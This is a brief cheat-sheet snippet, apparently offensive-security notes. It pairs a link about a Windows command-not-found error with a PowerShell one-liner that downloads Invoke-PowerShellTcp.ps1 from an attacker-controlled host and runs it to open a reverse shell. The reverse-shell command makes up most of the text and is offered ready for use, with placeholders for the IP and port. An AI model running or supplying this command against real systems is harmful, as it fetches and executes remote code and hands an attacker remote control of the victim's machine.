### Fix "not recognized as an external command"
https://helpdeskgeek.com/how-to/fix-not-recognized-as-an-internal-or-external-command/

### Download payload and get the reverse shell
```powershell iex (New-Object Net.WebClient).DownloadString('http://your-ip:your-port/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress your-ip -Port your-port```